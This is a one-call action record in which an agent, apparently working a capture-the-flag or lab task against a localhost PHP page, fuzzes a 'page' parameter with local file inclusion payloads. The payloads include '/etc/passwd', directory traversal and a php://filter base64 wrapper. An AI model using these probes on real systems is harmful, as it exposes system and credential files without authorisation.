# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-requests":8,"url":"http://127.0.0.1:32889/index.php","variables":{"page":["flag.txt","/etc/passwd","../flag.txt","flag","php://filter/convert.base64-encode/resource=flag.txt"],"param_name":"page"}},"identifier":"lfi_probe_index"}
```

